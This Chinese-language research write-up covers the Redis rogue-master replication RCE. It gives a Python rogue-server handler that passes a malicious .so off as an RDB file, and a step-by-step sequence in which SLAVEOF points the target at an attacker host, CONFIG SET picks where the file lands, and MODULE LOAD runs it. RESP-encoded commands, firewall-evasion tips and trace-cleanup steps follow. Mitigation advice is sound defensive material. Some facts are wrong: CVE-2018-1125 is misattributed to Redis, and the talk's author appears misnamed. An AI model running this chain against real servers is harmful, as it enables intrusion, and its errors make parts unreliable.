# Redis 主从复制攻击 (Rogue Redis / Replication RCE) 原理研究

> 本文档仅用于网络安全研究与防御。所述技术利用的是"配置不当 + Redis 设计特性"，并非 Redis 单一软件漏洞。攻击能否成功完全取决于目标实例的暴露程度、权限与版本。

## 1. 攻击概述与背景

### 1.1 这是什么攻击

Redis 主从复制攻击（业内常称 **Rogue Redis Server 攻击** 或 **Redis Replication RCE**）是一种利用 Redis 原生主从复制（replication）机制向目标实例投递恶意文件，并借助 `MODULE LOAD` 动态加载共享库（`.so`），从而实现任意代码执行（RCE）的攻击手法。

核心思路：
1. 攻击者先连接到目标 Redis（未授权或已知密码）；
2. 通过 `SLAVEOF attacker_ip attacker_port`（5.0 起别名 `REPLICAOF`）把目标变为"从节点"，攻击者本机运行一个伪装的 Redis master（rogue server）；
3. 利用全量同步（FULLRESYNC + RDB 传输）把一个**实际为恶意 `.so` 模块**的"RDB"写入目标磁盘可控路径；
4. 同步完成后令目标 `SLAVEOF NO ONE` 脱离复制，再 `MODULE LOAD` 加载该 `.so`；
5. 恶意模块注册了 `system.exec` / `system.rev` 等命令，调用即可执行任意系统命令，完成 RCE。

### 1.2 公开时间与背景

- 该手法真正广为流传源于 **2018 年 ZeroNights 会议**上的演讲《Redis post-exploitation》（Victor Vrantchan 提供），论文公开了"伪造 master + 主从同步写文件"的思路。
- 公开后不久出现系列开源 PoC：`n0b0dyCN/redis-rogue-server`（2019 年初）、`Ridter/redis-rce`（基于前者修改）、`RicterZ/RedisModules-ExecuteCommand`（恶意模块本体）。
- 严格意义上**没有一个 CVE 专门描述"Rogue Server RCE"**。它常被混入"未授权 Redis"系列风险中讨论。需区分的相关 CVE：
  - **CVE-2018-1125**：Redis `Client KILL`/`MONITOR` 信息泄露，与 RCE 无直接关系，常被误标。
  - **CVE-2022-0543**（CVSS 10.0）：Debian/Ubuntu 打包问题导致 Lua 沙箱逃逸，可直接 `eval` 执行命令，与本攻击是**不同利用面**，但同样针对暴露的 Redis。
- 影响范围：**Redis 4.x ~ 5.x（≤5.0.5）**在默认配置下完全可利用；6.x/7.x 在启用 `enable-module-command no` 等加固后失效，但若运维未加固仍可利用。

## 2. 前置条件 / 利用条件

### 2.1 目标 Redis 版本要求

| 条件 | 说明 |
|---|---|
| `MODULE LOAD` 引入版本 | **Redis 4.0.0**（2016-07）。低于 4.0 无法走"模块加载 RCE"链路，但仍可走 SSH 公钥 / crontab 写文件链。 |
| 受影响版本 | 4.x、5.x（≤5.0.5）默认配置可利用。 |
| `enable-module-command` | Redis **7.0** 引入。默认 `no`（即默认禁用 `MODULE LOAD/UNLOAD`）。设为 `no` 时模块加载链彻底失效。取值：`no` / `yes` / `local`（仅本地连接允许）。 |
| `enable-protected-configs` | Redis **7.0** 引入，默认 `no`。保护 `dir`、`dbfilename` 等可写文件路径类配置不可被远程 `CONFIG SET` 修改，直接切断本攻击对 `dir/dbfilename` 的控制。取值 `no/yes/local`。 |
| `sanitize-dump-payload` | Redis 7.0 引入，对 RDB/RESTORE 载荷做完整性校验（`no/yes/clients`），可拦住畸形 RDB 注入。 |
| `protected-mode` | Redis **3.2.0** 引入，默认 `yes`。无 bind、无密码时只响应 loopback，远程无法直接连入——是阻挡"未授权直连"的第一道关。 |

### 2.2 网络可达性要求（最关键约束）

- 攻击者必须能**正向 TCP 连接目标 6379**（或自定义端口）下发命令；
- **目标 Redis 进程必须能反向 TCP 连接攻击者 rogue server 监听端口**（PoC 默认 21000）。这是本攻击最易被防火墙拦死的环节：若目标出站受限（仅允许 80/443），攻击失败。可把 rogue server 端口改到 80/443/53 等常见放行端口绕过。
- 旧版本 Redis 在 `protected-mode yes` 且无 bind/无密码时拒绝非环回连接，需目标满足"bind 公网 或 配置了 requirepass 且攻击者已知密码"。

### 2.3 认证要求

- **理想情形**：无密码（`requirepass` 未设置）+ 对外暴露 → 可直接连入。
- 若设置了 `requirepass` 或 ACL（Redis 6+），攻击者需已知密码 / 拥有可执行 `CONFIG`、`SLAVEOF`、`MODULE` 的用户权限。
- `protected-mode` 与认证关系：开了 `protected-mode` 但**配了密码**时，远程带密码可连，攻击仍可成立。

### 2.4 权限要求

- 目标 Redis 必须允许执行：`CONFIG SET`（控 `dir`/`dbfilename`）、`SLAVEOF`/`REPLICAOF`、`MODULE LOAD`、`MODULE UNLOAD`。
- `rename-command` 若把上述任一命令置空或改名，对应环节即被阻断（例如 `rename-command CONFIG ""` 直接致死）。
- Redis 进程权限决定落盘可写目录与 RCE 权限：
  - 以 root 跑 → 可写 `/var/spool/cron/root`、`/root/.ssh/authorized_keys`、`/etc/...`，危害最大；
  - 以普通 redis 用户跑 → 通常只能写 `/tmp`、`/var/lib/redis` 等可写目录；模块加载链仍可 RCE（继承 redis 用户权限）。
- 文件系统：需存在一个 Redis 可写、且 `MODULE LOAD` 能按路径加载的目录（最常用 `/tmp`，或 Redis 当前 `dir`）。

### 2.5 文件系统可写目录要求

- `CONFIG SET dir <可写目录>` 指定 RDB 落盘目录；
- `CONFIG SET dbfilename exp.so` 指定文件名；
- 落盘后 `MODULE LOAD ./exp.so`（或绝对路径）加载。要求该路径对 Redis 进程可读可执行（dlopen）。`/tmp`、`/var/lib/redis`、Web 根目录（写 webshell 时）是常见选择。

## 3. 核心原理详解（重点）

### 3.1 Redis 主从复制协议流程

标准主从复制握手（slave → master）：

```
Replica(slave/目标)                  Master(rogue/攻击者)
  |                                      |
  | --- PING --------------------------> |
  | <--- +PONG ------------------------- |
  | --- REPLCONF listening-port <port> ->|   (告知从端口)
  | <--- +OK --------------------------- |
  | --- REPLCONF capa eof,psync2 ------> |   (声明能力，可选多轮)
  | <--- +OK --------------------------- |
  | --- PSYNC ? -1 --------------------> |   (首次同步，无 replid)
  | <--- +FULLRESYNC <replid> <offset>-- |   (要求全量同步)
  | <--- $<len>\r\n<RDB 二进制> -------- |   (RDB 以 Bulk String 传输)
  | (写盘 → 加载)                        |
  | <--- 缓冲的写命令流 ----------------> |
```

- `PSYNC ? -1` 表示从节点无任何历史，必然触发**全量同步**。
- master 回 `+FULLRESYNC <replid> <offset>\r\n` 后，紧接着用 **RESP Bulk String**（`$<字节数>\r\n<data>`）发送整个 RDB 文件。
- 从节点收到后**直接落盘**到 `dir`/`dbfilename` 指定的路径，再加载。

### 3.2 Rogue Server 的作用

攻击者实现的 rogue server **不需要完整 Redis**，只需能回应握手几步并吐出预制的"RDB"字节流即可。最小协议实现：

```python
def handle(self, data):
    if data.find("PING") > -1:
        resp = "+PONG\r\n"
    elif data.find("REPLCONF") > -1:
        resp = "+OK\r\n"
    elif data.find("AUTH") > -1:
        resp = "+OK\r\n"
    elif data.find("PSYNC") > -1 or data.find("SYNC") > -1:
        resp = "+FULLRESYNC " + "Z" * 40 + " 0\r\n"   # 伪造 40 字符 replid
        resp += "$" + str(len(payload)) + "\r\n"
        resp = resp.encode()
        resp += payload + b"\r\n"                       # 直接吐 .so 内容当 RDB
    return resp
```

要点：
- `replid` 用 40 个 `Z` 伪造即可，从节点不校验合法性，只接收并存储；
- `payload` 就是攻击者预编译的 `exp.so` **完整二进制内容**，被当作 RDB bulk 数据发出；
- 从节点收到 `$<len>\r\n<.so 内容>` 后，按当前 `dir/dbfilename` 落盘。

### 3.3 关键技巧：CONFIG SET 控制落盘路径

正常 RDB 落盘到 `dir/dump.rdb`。攻击者在触发同步**之前**先下发：

```
CONFIG SET dir /tmp
CONFIG SET dbfilename exp.so
```

这样从节点把 rogue server 发来的"RDB"写入 `/tmp/exp.so`。由于 RDB 内容是任意字节流（本质就是个文件传输通道），目标并不校验其是否为合法 RDB——它只是把收到的 bulk 数据原样写到 `dir/dbfilename`。该文件实际是攻击者的恶意 Redis 模块（ELF `.so`）。

> 注：若目标启用了 `sanitize-dump-payload yes`（Redis 7.0+），落盘后的 RDB 加载阶段会做校验，可能拒绝；但**单纯落盘写文件**这一步本身仍可能成功（取决于实现版本），所以 7.x 主要靠 `enable-module-command no` + `enable-protected-configs no` 来根治。

### 3.4 RDB 实为恶意模块，落盘后 MODULE LOAD

```
MODULE LOAD /tmp/exp.so
```

`.so` 被加载后，模块在 `RedisModule_OnLoad` 中注册自定义命令。本项目的模块注册了：

- **`system.exec "<cmd>"`**：通过 `popen` 执行系统命令并返回 stdout。

调用即 RCE。模块以 Redis 进程权限运行，故 RCE 权限 = Redis 进程权限。

### 3.5 完整攻击时序

1. 攻击者正向连目标 6379（带 `AUTH` 若需要，先 `INFO` 探测是否 `NOAUTH`）；
2. `SLAVEOF <attacker_ip> <attacker_port>` —— 令目标从节点指向 rogue server；
3. `CONFIG SET dir /tmp`、`CONFIG SET dbfilename exp.so` —— 控制落盘路径；
4. rogue server 在 `<attacker_port>` 监听，等待目标反向连入；
5. 目标发起复制握手：`PING → REPLCONF → PSYNC ? -1`，rogue server 回 `+FULLRESYNC` 后吐出 `.so` 字节流；
6. 目标把 `.so` 写盘到 `/tmp/exp.so`；
7. `MODULE LOAD /tmp/exp.so` —— 加载恶意模块；
8. `SLAVEOF NO ONE` —— 脱离复制状态，恢复正常服务；
9. 调用 `system.exec "id"` 执行命令验证 RCE；
10. **清理**：
    - `MODULE UNLOAD exp` 卸载模块；
    - `system.exec "rm -f /tmp/exp.so"` 删除模块文件；
    - `CONFIG SET dbfilename dump.rdb` 恢复文件名；
    - `CONFIG SET dir <原始dir>` 恢复目录；
    - 关闭连接。

## 4. 关键 Redis 协议细节（RESP / PSYNC 报文字节级）

### 4.1 RESP 基础

- 行尾 `\r\n`；
- 简单字符串：`+OK\r\n` / `+PONG\r\n`；
- 错误：`-ERR ...\r\n`；
- Bulk String：`$<字节数>\r\n<data>\r\n`，`$-1\r\n` 表 nil；
- 数组（命令）：`*<元素数>\r\n$<len>\r\n<arg>\r\n...`。

### 4.2 命令编码示例

`SLAVEOF 1.2.3.4 21000` 编码：

```
*3\r\n$7\r\nSLAVEOF\r\n$7\r\n1.2.3.4\r\n$5\r\n21000\r\n
```

`CONFIG SET dbfilename exp.so`：

```
*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$10\r\ndbfilename\r\n$6\r\nexp.so\r\n
```

`MODULE LOAD /tmp/exp.so`：

```
*3\r\n$6\r\nMODULE\r\n$4\r\nLOAD\r\n$12\r\n/tmp/exp.so\r\n
```

### 4.3 复制握手字节级流

从节点（目标）发出（inline 或 RESP 均可，Redis 都接受）：

```
PING\r\n                                          → +PONG\r\n
REPLCONF listening-port 6379\r\n                  → +OK\r\n
REPLCONF capa eof,psync2\r\n                      → +OK\r\n
PSYNC ? -1\r\n                                    → +FULLRESYNC <replid 40hex> <offset>\r\n
                                                    $<n>\r\n<RDB/so bytes>\r\n
```

rogue server 关键回包：

```
+FULLRESYNC ZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZ 0\r\n
$<文件字节数>\r\n
<exp.so 的完整 ELF 二进制>\r\n
```

### 4.4 RDB 文件格式（用于理解为何 .so 能当 RDB 传）

合法 RDB 结构：

```
魔数: "REDIS0011"  (0x52 0x45 0x44 0x49 0x53 0x30 0x30 0x31 0x31)
辅助字段 (redis-version, redis-bits, ctime, used-mem, repl-stream-db, ...)
数据库选择器 + KV 数据 (类型 + key + value + TTL)
EOF 标记: 0xFF
8 字节 CRC64 校验
```

**关键点**：在本攻击中，rogue server 发出的 bulk 内容**根本不是合法 RDB**，而是 ELF `.so`。目标从节点在"接收并写盘"这一步并不解析内容——它只是把 bulk 字节按 `dir/dbfilename` 落盘。只有在"加载 RDB 进内存"那一步才会校验，而攻击者压根不让它走加载步骤：写盘后立即 `MODULE LOAD` 直接当共享库用。这就是该利用最巧妙之处：**把复制通道降级为一个任意文件写原语**。

## 5. 已公开的工具与 PoC

| 工具 | 地址 | 实现差异 |
|---|---|---|
| **redis-rogue-server** | https://github.com/n0b0dyCN/redis-rogue-server | 原版。Python3，针对 Redis ≤5.0.5。自带预编译 `exp.so`（基于 RedisModulesSDK）。支持交互 shell（`i`）与反弹 shell（`r`）。参数 `--rhost/--rport/--lhost/--lport/--exp/-v`。 |
| **redis-rce** | https://github.com/Ridter/redis-rce | 基于 `n0b0dyCN/redis-rogue-server` 修改。Python3，针对 Redis 4.x/5.x。更精简，默认模块文件 `exp_lin.so`，新增 `-a/--auth` 支持 Redis 密码。rogue server 最小化只回 PONG/OK/FULLRESYNC+payload。卸载时 `MODULE UNLOAD system`。 |
| **RedisModules-ExecuteCommand** | https://github.com/RicterZ/RedisModules-ExecuteCommand | 恶意模块**本体**（被前两者当 payload 用）。注册 `system.exec`（执行命令返 stdout）与 `system.rev`（反弹 shell）。用 RedisModulesSDK 编译。 |

## 6. 修复与缓解

### 6.1 Redis 官方修复 / 加固（按版本）

| 版本 | 改动 |
|---|---|
| 3.2.0 | 引入 `protected-mode`，默认 `yes`，无 bind 无密码时仅响应 loopback。 |
| 4.0.0 | 引入 `MODULE LOAD`（攻击面诞生）。 |
| 6.0 | 引入 ACL，可按用户限制 `@admin/@dangerous` 命令（含 `MODULE`、`CONFIG`、`SLAVEOF`）。 |
| 7.0 | 引入三大安全开关，**默认 `no`（即默认禁用）**：`enable-protected-configs`、`enable-module-command`、`enable-debug-command`。取值均为 `no/yes/local`。引入 `sanitize-dump-payload`（`no/yes/clients`）对 RDB/RESTORE 载荷做完整性校验。 |

> 7.0 默认即把本攻击的两条关键命令（`CONFIG SET dir/dbfilename` 与 `MODULE LOAD`）都关掉，是真正意义上的"默认安全"。运维若显式设为 `yes` 则重新暴露。

### 6.2 最佳实践

1. **网络层**：`bind 127.0.0.1`（或内网 IP），禁止监听公网；防火墙仅放行可信来源到 6379。
2. **认证**：设置强 `requirepass`；6.0+ 用 ACL 细粒度授权，业务账号不给 `@admin/@dangerous`。
3. **命令层**：7.0+ 保持 `enable-module-command no`、`enable-protected-configs no`、`enable-debug-command no`；低版本用 `rename-command` 禁用危险命令。
4. **权限层**：**绝不以 root 运行 Redis**；专用 `redis` 低权用户，限制其可写目录；`dir` 指向仅 redis 可写的目录。
5. **监控**：监控 `SLAVEOF/REPLICAOF`、`CONFIG SET dir/dbfilename`、`MODULE LOAD` 调用；监控 Redis 进程异常出站连接。

## 7. 参考资料

- Redis 官方复制文档：https://redis.io/docs/latest/operate/oss_and_stack/management/replication/
- Redis `MODULE LOAD` 命令文档：https://redis.io/commands/module-load/
- Redis 安全概述：https://redis.io/docs/latest/operate/oss_and_stack/management/security/
- Redis 7.0 `redis.conf`：https://github.com/redis/redis/blob/7.0/redis.conf
- ZeroNights 2018《Redis post-exploitation》：https://2018.zeronights.ru/wp-content/uploads/materials/15-redis-post-exploitation.pdf
- n0b0dyCN/redis-rogue-server：https://github.com/n0b0dyCN/redis-rogue-server
- Ridter/redis-rce：https://github.com/Ridter/redis-rce
- RicterZ/RedisModules-ExecuteCommand：https://github.com/RicterZ/RedisModules-ExecuteCommand
- CVE-2022-0543（Debian Lua 沙箱逃逸）：https://nvd.nist.gov/vuln/detail/CVE-2022-0543
